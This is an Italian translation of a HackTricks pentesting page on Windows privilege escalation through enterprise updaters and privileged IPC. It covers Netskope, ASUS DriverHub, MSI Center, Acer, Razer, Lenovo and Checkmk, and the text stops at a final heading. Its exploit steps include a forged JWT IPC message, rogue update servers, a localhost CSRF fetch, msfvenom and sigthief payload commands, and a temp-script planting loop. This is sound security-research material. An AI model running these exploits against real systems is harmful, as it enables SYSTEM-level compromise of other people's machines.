# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>Abuso degli aggiornamenti automatici aziendali e dell’IPC privilegiato (ad es. Netskope, ASUS e MSI)

{{#include ../../banners/hacktricks-training.md}}

Questa pagina generalizza una classe di catene di escalation dei privilegi locali di Windows riscontrate negli agent e negli updater aziendali per endpoint, che espongono un’interfaccia IPC facilmente accessibile e un flusso di aggiornamento privilegiato. Un esempio rappresentativo è Netskope Client per Windows < R129 (CVE-2025-0309), in cui un utente con privilegi limitati può forzare la registrazione verso un server controllato da un aggressore e poi inviare un MSI malevolo che il servizio SYSTEM installa.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

Idee chiave riutilizzabili contro prodotti simili:
- Abusare dell’IPC localhost di un servizio privilegiato per forzare una nuova registrazione o riconfigurarlo verso un server dell’aggressore.
- Implementare gli endpoint di aggiornamento del fornitore, distribuire una CA radice attendibile fraudolenta e indirizzare l’updater verso un pacchetto malevolo “firmato”.
- Eludere i controlli deboli del firmatario (liste di autorizzazione CN), i flag digest facoltativi e le proprietà MSI permissive.
- Se l’IPC è “crittografato”, ricavare la chiave/IV da identificatori del computer leggibili da tutti e archiviati nel registro.
- Se il servizio limita i chiamanti in base al percorso dell’immagine o al nome del processo, iniettare codice in un processo presente nella lista di autorizzazione oppure avviarne uno in stato sospeso e caricare la DLL con una modifica minima del contesto del thread.

Anche i servizi TCP locali personalizzati meritano lo stesso esame dell’identità e dei confini di input, anche quando richiedono un PIN o altre credenziali dell’applicazione. Associare il listener al relativo processo e all’account di servizio effettivo, quindi esaminare il binario/la versione esatti distribuiti e verificare se la lunghezza dei campi controllati dal chiamante viene controllata prima di copiarli in buffer a dimensione fissa o di usarli per costruire un comando per un processo figlio. [Le indicazioni di Microsoft sugli overflow del buffer](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns) spiegano perché gli input esterni non verificati sono pericolosi nel codice nativo con privilegi elevati. Un listener loopback, una credenziale codificata nel programma o il solo nome di un processo non dimostrano la presenza di corruzione della memoria o l’esecuzione come SYSTEM; raggiungibilità, autorizzazione, percorso del codice e mitigazioni restano condizioni distinte. Mantenere passiva l’enumerazione di routine, invece di inviare a un servizio attivo input di lunghezza tale da provocare un crash.

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) Forzare la registrazione verso un server dell’aggressore tramite IPC localhost

Molti agent includono un processo UI in modalità utente che comunica tramite TCP localhost con un servizio SYSTEM usando JSON.

Osservato in Netskope:
- UI: stAgentUI (integrità bassa) ↔ Servizio: stAgentSvc (SYSTEM)
- ID comando IPC 148: IDP_USER_PROVISIONING_WITH_TOKEN

Procedura di exploit:
1) Creare un token JWT di registrazione le cui dichiarazioni controllino l’host backend (ad es. AddonUrl). Usare alg=None, così non è necessaria alcuna firma.
2) Inviare il messaggio IPC che richiama il comando di provisioning con il proprio JWT e il nome del tenant:

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) Il servizio inizia a contattare il server fraudolento per la registrazione/configurazione, ad es.:
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- Se la verifica del chiamante si basa sul percorso/nome, avvia la richiesta da un binario del fornitore inserito nell’elenco degli elementi consentiti (vedi §4).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>IPC di gestione esposto alla rete

Questo confine di fiducia non è sempre limitato al localhost. Nel caso segnalato di MyReport Updater 2.1.1, un servizio `LocalSystem` era in ascolto su tutte le interfacce e accettava una modifica non autenticata della configurazione gRPC per l’host di riferimento, la porta e la modalità operativa. Per la variante remota erano necessari sia l’accesso di rete al listener sia l’accesso in uscita dal servizio al riferimento scelto. Valuta questi aspetti separatamente dalla possibilità che il successivo flusso del pacchetto superi il confine di scrittura dei file.<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) Dirottare il canale di aggiornamento per eseguire codice come SYSTEM

Una volta che il client comunica con il tuo server, implementa gli endpoint previsti e indirizzalo verso un MSI controllato dall’attaccante. Sequenza tipica:

1) /v2/config/org/clientconfig → Restituisci una configurazione JSON con un intervallo di aggiornamento molto breve, ad es.:
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → Restituisci un certificato CA PEM. Il servizio lo installa nell’archivio Autorità di certificazione radice attendibili del computer locale.
3) /v2/checkupdate → Fornisci metadati che rimandano a un MSI malevolo e a una versione falsa.

Come aggirare i controlli più comuni riscontrati in pratica:
- Elenco di CN dei firmatari consentiti: il servizio potrebbe controllare soltanto che il CN del Subject sia uguale a “netSkope Inc” o “Netskope, Inc.”. La tua CA fraudolenta può rilasciare un certificato finale con quel CN e firmare l’MSI.
- Proprietà CERT_DIGEST: includi una proprietà MSI innocua denominata CERT_DIGEST. Nessun controllo in fase di installazione.
- Verifica facoltativa del digest: un flag di configurazione (ad es. check_msi_digest=false) disattiva la convalida crittografica aggiuntiva.

Risultato: il servizio SYSTEM installa il tuo MSI da
C:\ProgramData\Netskope\stAgent\data\*.msi
eseguendo codice arbitrario come NT AUTHORITY\SYSTEM.<sup>[[1]](#references)[[2]](#references)</sup>

Lezione sull’aggiramento delle patch: se un fornitore reagisce inserendo nell’elenco degli elementi consentiti un piccolo insieme di domini “attendibili”, anziché autenticare crittograficamente la sorgente dell’aggiornamento, cerca redirector o proxy inversi di proprietà del fornitore che consentano comunque di reindirizzare il traffico. Nel caso di Netskope, ricerche successive pubbliche hanno mostrato che un elenco di domini consentiti dell’epoca R129 poteva ancora essere aggirato tramite `rproxy.goskope.com`, che fungeva da proxy per contenuti controllati dall’attaccante ospitati su Azure App Service. Considera gli elenchi di nomi host consentiti un ostacolo, non un confine di fiducia.<sup>[[14]](#references)</sup>

Un’altra modalità di errore è rappresentata dai **metadati del pacchetto coerenti al loro interno ma non autenticati**. Nel caso di MyReport, un riferimento controllato dall’attaccante serviva un archivio modificato, mentre un intermediario alterava il digest MD5 e le risposte relative alle dimensioni del fornitore prima che raggiungessero l’aggiornatore. La corrispondenza di quei valori verificava la coerenza delle risposte, non la provenienza dal fornitore; non era necessario alcun attacco di collisione MD5. Una directory di installazione scelta dal chiamante ha poi trasformato l’estrazione con privilegi elevati in un confine di scrittura dei file. La primitiva di caricamento DLL risultante è trattata nella sezione [concatenare una scrittura arbitraria di file con il dirottamento di DLL](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack).<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) Forgiatura di richieste IPC crittografate (se presenti)

A partire da R127, Netskope ha racchiuso il JSON IPC in un campo encryptData dall’aspetto di una stringa Base64. L’analisi ha rivelato l’uso di AES con chiave e IV derivati da valori del registro leggibili da qualsiasi utente:
- Chiave = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

Gli aggressori possono riprodurre la crittografia e inviare comandi validi crittografati da un utente standard.<sup>[[1]](#references)[[2]](#references)</sup> Suggerimento generale: se un agente inizia all’improvviso a «crittografare» il proprio IPC, cercate ID dispositivo, GUID di prodotto e ID di installazione in HKLM come materiale di partenza.

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) Elusione degli elenchi di autorizzazione dei chiamanti IPC (controlli di percorso/nome)

Alcuni servizi tentano di autenticare il peer recuperando il PID della connessione TCP e confrontando il percorso/nome dell’immagine con i binari del fornitore autorizzati, situati in Program Files (ad es. stagentui.exe, bwansvc.exe, epdlp.exe).

Due metodi pratici di elusione:
- Iniettare una DLL in un processo autorizzato (ad es. nsdiag.exe) e inoltrare le richieste IPC dall’interno.
- Avviare un binario autorizzato in stato sospeso e inizializzare la DLL proxy senza CreateRemoteThread (vedere §5) per soddisfare le regole anti-manomissione applicate dal driver.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) Iniezione compatibile con la protezione anti-manomissione: processo sospeso + patch a NtContinue

Spesso i prodotti includono un driver minifilter/con callback OB (ad es. Stadrv) che rimuove i diritti pericolosi dagli handle dei processi protetti:
- Processo: rimuove PROCESS_TERMINATE, PROCESS_CREATE_THREAD, PROCESS_VM_READ, PROCESS_DUP_HANDLE, PROCESS_SUSPEND_RESUME
- Thread: limita i diritti a THREAD_GET_CONTEXT, THREAD_QUERY_LIMITED_INFORMATION, THREAD_RESUME, SYNCHRONIZE

Un loader affidabile in modalità utente che rispetta questi vincoli:
1) Creare un processo con CreateProcess usando un binario del fornitore e il flag CREATE_SUSPENDED.
2) Ottenere gli handle ancora consentiti: PROCESS_VM_WRITE | PROCESS_VM_OPERATION per il processo e un handle del thread con THREAD_GET_CONTEXT/THREAD_SET_CONTEXT (oppure solo THREAD_RESUME, se si applica la patch al codice a un RIP noto).
3) Sovrascrivere ntdll!NtContinue (o un altro thunk iniziale sicuramente mappato) con un piccolo stub che chiama LoadLibraryW sul percorso della DLL, quindi torna al codice chiamante.
4) Chiamare ResumeThread per attivare lo stub nel processo e caricare la DLL.

Poiché non hai usato PROCESS_CREATE_THREAD o PROCESS_SUSPEND_RESUME su un processo già protetto (l’hai creato tu), la policy del driver viene rispettata.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) Strumenti pratici
- NachoVPN (plugin di Netskope) automatizza una CA non autorizzata e la firma di MSI malevoli, e fornisce gli endpoint necessari: /v2/config/org/clientconfig, /config/ca/cert, /v2/checkupdate.<sup>[[3]](#references)</sup>
- UpSkope è un client IPC personalizzato che crea messaggi IPC arbitrari (con crittografia AES facoltativa) e include l’iniezione in un processo sospeso per inviare richieste da un binario autorizzato.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) Procedura rapida di triage per superfici di aggiornamento/IPC sconosciute

Di fronte a un nuovo agente endpoint o a una suite di «helper» per schede madri, di solito basta un rapido flusso di lavoro per capire se si tratta di un promettente obiettivo di escalation dei privilegi:<sup>[[6]](#references)</sup>

1) Elenca i listener di loopback e riconducili ai processi del produttore:

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) Elenca le named pipe candidate:

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) Esamina i dati di routing basati sul registro usati dai server IPC basati su plugin:

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) Estrai prima i nomi degli endpoint, le chiavi JSON e gli ID dei comandi dal client in modalità utente. Le interfacce basate su Electron/.NET, anche quando sono compattate, rivelano spesso l'intero schema:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) Individua il criterio di fiducia effettivo, non soltanto il percorso di codice che alla fine avvia il processo:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

Schemi a cui dare la priorità:
- L'uso di `CryptQueryObject` e l'analisi dei certificati senza `WinVerifyTrust` indicano di solito che «il certificato esiste» è stato interpretato come «il certificato è attendibile», consentendo la clonazione di certificati o altri trucchi con falsi firmatari.
- I controlli di sottostringa o suffisso su `Origin`, `Referer`, URL di download, nomi di processo o CN del firmatario non costituiscono autenticazione. `contains(".vendor.com")` è in genere sfruttabile con domini simili controllati dall'attaccante.
- Se l'interfaccia grafica con privilegi inferiori decide che «il file è attendibile» e il broker SYSTEM si limita a usare quel risultato, spesso basta correggere o reimplementare la DLL/JS lato client per aggirare completamente il confine di sicurezza (convalida suddivisa in stile Razer).
- Se il broker copia un payload in `%TEMP%`/`C:\Windows\Temp` e poi lo convalida o lo pianifica da quel percorso, verifica subito la presenza di finestre di sostituzione TOCTOU e di moduli plugin adiacenti che espongono wrapper alternativi `ExecuteTask()` con controlli meno rigorosi.<sup>[[6]](#references)</sup>

Per gli obiettivi che fanno ampio uso di named pipe, PipeViewer è un modo rapido per individuare DACL deboli e pipe raggiungibili da remoto prima di iniziare ad analizzare a fondo il protocollo.<sup>[[11]](#references)</sup>

Se l'obiettivo autentica i chiamanti solo tramite PID, percorso dell'immagine o nome del processo, consideralo un ostacolo, non un confine di sicurezza: spesso basta iniettare codice nel client legittimo o effettuare la connessione da un processo inserito nell'elenco consentito per superare i controlli del server. Per le named pipe in particolare, [questa pagina sull'impersonificazione del client e l'abuso delle pipe](named-pipe-client-impersonation.md) approfondisce la tecnica.

Per un **broker privilegiato di pulizia o ripristino**, esamina il confine di fiducia dei percorsi oltre all'ACL della pipe. Un chiamante con privilegi inferiori potrebbe riuscire a selezionare una destinazione di ripristino o a rinominare un artefatto di backup preparato in una directory condivisa, anche se l'eseguibile del servizio e la relativa directory di installazione sono protetti. Verifica separatamente che il chiamante possa raggiungere il comando di ripristino, modificare l'input o il nome file preparato esatto, che il broker venga eseguito con un'identità superiore e che l'operazione di ripristino scriva effettivamente nel percorso protetto selezionato. Una directory di staging scrivibile o una pipe leggibile, da sole, non dimostrano la possibilità di scrivere arbitrariamente con privilegi elevati; la mappatura della destinazione e il comportamento del servizio devono essere esaminati nel codice o verificati in modo controllato. Non eseguire un comando di pulizia sconosciuto durante l'enumerazione passiva, perché potrebbe eliminare file dell'utente.

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) Broker modulari per componenti aggiuntivi autenticati solo tramite firme del produttore (modello Lenovo Vantage)

Una variante più recente da cercare è il **broker RPC con client firmato**: un processo desktop Lenovo firmato con privilegi inferiori comunica con un servizio SYSTEM, che instrada comandi JSON verso una serie di componenti aggiuntivi descritti in XML in `%ProgramData%`. Una volta ottenuta l'esecuzione di codice **all'interno di un qualsiasi client firmato accettato**, ogni contratto `runas="system"` entra a far parte della superficie di attacco.<sup>[[15]](#references)</sup>

Primitive di grande interesse emerse dalle ricerche su Lenovo Vantage:
- **Fidarsi del chiamante perché firmato dal produttore**: i ricercatori hanno ottenuto un contesto autenticato copiando un EXE firmato da Lenovo in una directory scrivibile e sfruttando un side-loading di DLL (`profapi.dll`) per eseguire codice arbitrario all'interno di un client già considerato attendibile dal servizio.
- **Individuazione della superficie di attacco basata sui manifest**: i componenti aggiuntivi sono dichiarati in `C:\ProgramData\Lenovo\Vantage\Addins\*.xml`; diversi contratti vengono eseguiti come `SYSTEM`, quindi enumerare questi manifest spesso rivela i verbi privilegiati effettivi più rapidamente che sottoporre a reverse engineering il broker stesso.
- **Bug nei singoli comandi dietro il canale autenticato**: una volta entrati nel client attendibile, le ricerche pubbliche hanno individuato traversal dei percorsi e condizioni di race nei verbi di aggiornamento/installazione, uso improprio di SQL non parametrizzato nei database privilegiati delle impostazioni e controlli dei percorsi del registro basati su sottostringhe che consentivano scritture al di fuori dell'hive previsto.

Ricognizione utile su un bersaglio:

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

Indicazione pratica: ogni volta che una suite di strumenti espone un broker che prima autentica il **processo chiamante** e solo dopo inoltra le richieste a decine di comandi di plugin/componenti aggiuntivi, non fermarti dopo aver aggirato il controllo di fiducia iniziale. Estrai la tabella dei manifest/contratti e sottoponi a fuzzing ogni verbo con privilegi elevati singolarmente; il canale autenticato spesso nasconde diversi bug di seconda fase.

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) CSRF da browser a localhost contro API HTTP privilegiate (ASUS DriverHub)

DriverHub include un servizio HTTP in modalità utente (ADU.exe) su 127.0.0.1:53000 che si aspetta chiamate dal browser provenienti da https://driverhub.asus.com. Il filtro dell'origine si limita a eseguire `string_contains(".asus.com")` sull'header Origin e sugli URL di download esposti da `/asus/v1.0/*`. Qualsiasi host controllato dall'aggressore, come `https://driverhub.asus.com.attacker.tld`, supera quindi il controllo e può inviare richieste che modificano lo stato tramite JavaScript.<sup>[[6]](#references)</sup> Vedi le [nozioni di base sulla CSRF](../../pentesting-web/csrf-cross-site-request-forgery.md) per ulteriori modalità di aggiramento.

Procedura pratica:
1) Registra un dominio che includa `.asus.com` e ospita lì una pagina web malevola.
2) Usa `fetch` o XHR per chiamare un endpoint privilegiato (ad es. `Reboot`, `UpdateApp`) su `http://127.0.0.1:53000`.
3) Invia il corpo JSON previsto dal gestore: il JavaScript compresso del frontend mostra lo schema qui sotto.

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

Anche l'interfaccia a riga di comando PowerShell mostrata qui sotto funziona se l'header Origin viene falsificato impostandolo sul valore attendibile:

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

Qualsiasi visita del browser al sito dell'aggressore diventa quindi una CSRF locale con 1 clic (o senza clic tramite `onload`) che aziona un helper con privilegi SYSTEM.

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) Verifica insicura della firma del codice e clonazione del certificato (ASUS UpdateApp)

`/asus/v1.0/UpdateApp` scarica eseguibili arbitrari definiti nel corpo JSON e li memorizza nella cache in `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp`. La convalida dell'URL di download riutilizza la stessa logica basata su sottostringhe, quindi `http://updates.asus.com.attacker.tld:8000/payload.exe` viene accettato. Dopo il download, ADU.exe si limita a verificare che il PE contenga una firma e che la stringa Subject corrisponda ad ASUS prima di eseguirlo: niente `WinVerifyTrust`, nessuna convalida della catena.

Per sfruttare il flusso:
1) Crea un payload (ad es. `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`).
2) Clona al suo interno il firmatario ASUS (ad es. `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`).
3) Ospita `pwn.exe` su un dominio simile a `.asus.com` e avvia UpdateApp tramite la CSRF del browser descritta sopra.

Poiché entrambi i filtri Origin e URL si basano su sottostringhe e il controllo del firmatario confronta solo stringhe, DriverHub scarica ed esegue il binario dell’aggressore con i propri privilegi elevati.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) TOCTOU nei percorsi di copia/esecuzione dell’updater (MSI Center CMD_AutoUpdateSDK)

Il servizio SYSTEM di MSI Center espone un protocollo TCP in cui ogni frame è `4-byte ComponentID || 8-byte CommandID || ASCII arguments`. Il componente principale (ID componente `0f 27 00 00`) include `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}`. Il relativo handler:
1) Copia l’eseguibile fornito in `C:\Windows\Temp\MSI Center SDK.exe`.
2) Verifica la firma tramite `CS_CommonAPI.EX_CA::Verify` (il subject del certificato deve essere uguale a “MICRO-STAR INTERNATIONAL CO., LTD.” e `WinVerifyTrust` deve avere esito positivo).
3) Crea un’attività pianificata che esegue il file temporaneo come SYSTEM con argomenti controllati dall’aggressore.

Il file copiato non è bloccato tra la verifica e `ExecuteTask()`. Un aggressore può:
- Inviare il frame A indicando un binario legittimo firmato da MSI (garantendo il superamento del controllo della firma e l’accodamento dell’attività).
- Condurre una gara inviando ripetuti messaggi Frame B che indicano un payload malevolo, sovrascrivendo `MSI Center SDK.exe` subito dopo il completamento della verifica.

Quando l’attività pianificata viene avviata, esegue il payload sovrascritto come SYSTEM, nonostante sia stato convalidato il file originale. Per sfruttare la vulnerabilità in modo affidabile si usano due goroutine/thread che inviano ripetutamente CMD_AutoUpdateSDK finché non si vince la finestra TOCTOU.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) Abuso di IPC personalizzato a livello SYSTEM e impersonificazione (MSI Center + Acer Control Centre)

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>Set di comandi TCP di MSI Center
- Ogni plugin/DLL caricato da `MSI.CentralServer.exe` riceve un ID componente memorizzato in `HKLM\SOFTWARE\MSI\MSI_CentralServer`. I primi 4 byte di un frame selezionano il componente, consentendo agli aggressori di instradare comandi a moduli arbitrari.
- I plugin possono definire i propri gestori di attività. `Support\API_Support.dll` espone `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}` e chiama direttamente `API_Support.EX_Task::ExecuteTask()` senza **alcuna convalida della firma** – qualsiasi utente locale può indicargli `C:\Users\<user>\Desktop\payload.exe` e ottenere in modo deterministico l’esecuzione come SYSTEM.
- L’analisi del traffico loopback con Wireshark o l’ispezione dei binari .NET in dnSpy rivela rapidamente la corrispondenza tra componenti e comandi; è quindi possibile riprodurre i frame con client personalizzati in Go/Python.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Named pipe e livelli di impersonificazione di Acer Control Centre
- `ACCSvc.exe` (SYSTEM) espone `\\.\pipe\treadstone_service_LightMode` e la relativa ACL discrezionale consente l’accesso a client remoti (ad es. `\\TARGET\pipe\treadstone_service_LightMode`). L’invio dell’ID comando `7` insieme a un percorso di file richiama la routine del servizio che avvia processi.
- La libreria client serializza un byte terminatore speciale (113) insieme agli argomenti. L’instrumentazione dinamica con Frida/`TsDotNetLib` (per suggerimenti sull’instrumentazione, vedi [Strumenti di reverse engineering e metodi di base](../../reversing/reversing-tools-basic-methods/README.md)) mostra che l’handler nativo associa questo valore a un `SECURITY_IMPERSONATION_LEVEL` e a un SID di integrità prima di chiamare `CreateProcessAsUser`.
- Sostituendo 113 (`0x71`) con 114 (`0x72`) si passa al ramo generico, che mantiene il token SYSTEM completo e imposta un SID a integrità elevata (`S-1-16-12288`). Il binario avviato viene quindi eseguito come SYSTEM senza restrizioni, sia localmente sia su un’altra macchina.
- A questo si aggiunge il flag dell’installer esposto (`Setup.exe -nocheck`) per installare ACC anche su VM di laboratorio e provare la pipe senza hardware del produttore.<sup>[[6]](#references)</sup>

Questi bug IPC evidenziano perché i servizi localhost devono imporre l’autenticazione reciproca (SID ALPC, filtri `ImpersonationLevel=Impersonation` e filtraggio dei token) e perché l’helper di ogni modulo per “eseguire binari arbitrari” deve applicare le stesse verifiche del firmatario.

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) Helper “elevator” COM/IPC basati su una debole convalida in modalità utente (Razer Synapse 4)

Razer Synapse 4 ha aggiunto un altro schema utile a questa famiglia: un utente con privilegi limitati può chiedere a un helper COM di avviare un processo tramite `RzUtility.Elevator`, mentre la decisione di attendibilità è delegata a una DLL in modalità utente (`simple_service.dll`) anziché essere applicata in modo robusto all’interno del confine privilegiato.

Percorso di sfruttamento osservato:
- Creare un’istanza dell’oggetto COM `RzUtility.Elevator`.
- Chiamare `LaunchProcessNoWait(<path>, "", 1)` per richiedere l’avvio con privilegi elevati.
- Nel PoC pubblico, il controllo della firma PE all’interno di `simple_service.dll` viene disattivato con una patch prima di inviare la richiesta, consentendo l’avvio di un eseguibile arbitrario scelto dall’aggressore.<sup>[[6]](#references)[[10]](#references)</sup>

Invocazione PowerShell minima:

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

Indicazione generale: quando si esegue il reverse engineering di suite di “helper”, non fermarsi alle connessioni TCP su localhost o alle named pipe. Verificare la presenza di classi COM con nomi come `Elevator`, `Launcher`, `Updater` o `Utility`, quindi verificare se il servizio privilegiato convalida direttamente il file binario di destinazione oppure si limita a fidarsi di un risultato calcolato da una DLL client in modalità utente modificabile con una patch. Questo schema non si limita a Razer: qualsiasi architettura suddivisa in cui il broker con privilegi elevati si affida a una decisione di autorizzazione o negazione proveniente dal lato con privilegi limitati è una possibile superficie per l’escalation dei privilegi.


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>Esecuzione di script temporanei prevedibili durante la riparazione MSI (Checkmk Agent / CVE-2024-0670)

Alcuni agenti Windows eseguono ancora azioni privilegiate scrivendo un file temporaneo `.cmd` in `C:\Windows\Temp` ed eseguendolo come `SYSTEM`. Se il nome del file è prevedibile e il servizio non ricrea in modo sicuro i file già esistenti, un utente con privilegi limitati può creare in anticipo il futuro file temporaneo impostandolo come **sola lettura** e fare in modo che il processo privilegiato esegua contenuto controllato dall’aggressore anziché il proprio script.

Osservato nelle build vulnerabili di Checkmk Agent:
- schema dei file temporanei: `cmk_all_<PID>_1.cmd`
- rami interessati: `2.0.0`, `2.1.0`, `2.2.0`
- trigger: **riparazione** MSI del pacchetto agente memorizzato nella cache<sup>[[8]](#references)[[9]](#references)</sup>

سير عمل عملي:
1. Stimare un intervallo realistico di PID basandosi sugli ID dei processi attuali o sul PID dell’agente in esecuzione.
2. Scrivere un payload `.cmd` breve in **ASCII** (`Set-Content -Encoding Ascii` o reindirizzamento di `cmd.exe`; evitare l’output PowerShell UTF-16 per i file batch).
3. Creare file con `C:\Windows\Temp\cmk_all_<PID>_1.cmd` nell’intervallo individuato e impostarli come di sola lettura.
4. Attivare la riparazione dell’MSI memorizzato nella cache, affinché il servizio privilegiato tenti di rigenerare ed eseguire lo script temporaneo.<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

Se il prodotto vulnerabile è installato con Windows Installer, associare l’MSI memorizzato nella cache, dal nome apparentemente casuale e situato in `C:\Windows\Installer`, al nome del prodotto prima di attivare la riparazione:<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

Note operative:
- `qwinsta` è utile quando `msiexec /fa` non riesce da una shell WinRM non interattiva e occorre capire se una sessione desktop esistente o disconnessa può attivare correttamente la riparazione.<sup>[[7]](#references)</sup>
- Questo schema si applica anche ad altri agenti endpoint e programmi di aggiornamento che **creano script temporanei in percorsi scrivibili da chiunque e in seguito li eseguono come SYSTEM**. Verifica la presenza di nomi prevedibili, l'assenza di creazione esclusiva e flussi di riparazione o aggiornamento attivabili su richiesta.

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>Riparazione interattiva dell'installer e console con privilegi elevati

PDF24 Creator 11.15.1 illustra un rischio distinto legato alla riparazione MSI: durante la riparazione, l'azione personalizzata di installazione della stampante può avviare una console visibile con privilegi SYSTEM. Nella versione 11.15.2 il fornitore ha modificato l'installer MSI per correggere questo comportamento. Una versione precedente del prodotto è solo un indizio per il triage. Verifica il pacchetto MSI registrato o raggiungibile, se l'utente può avviare la riparazione, se sono presenti l'azione personalizzata vulnerabile e il ritardo del file di log, e se un desktop interattivo può rendere visibile la console. Il ritardo segnalato utilizzava un oplock su `faxPrnInst.log`; la semplice possibilità di scrivere nel file non è l'unica condizione di accesso. Una shell non interattiva, un pacchetto inaccessibile o un installer aggiornato possono interrompere la catena. Questo problema non dipende da `AlwaysInstallElevated` ed è diverso dalla sostituzione di uno script temporaneo con nome prevedibile.

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>Dirottamento remoto della supply chain tramite convalida debole dell'aggiornamento (WinGUp / Notepad++)

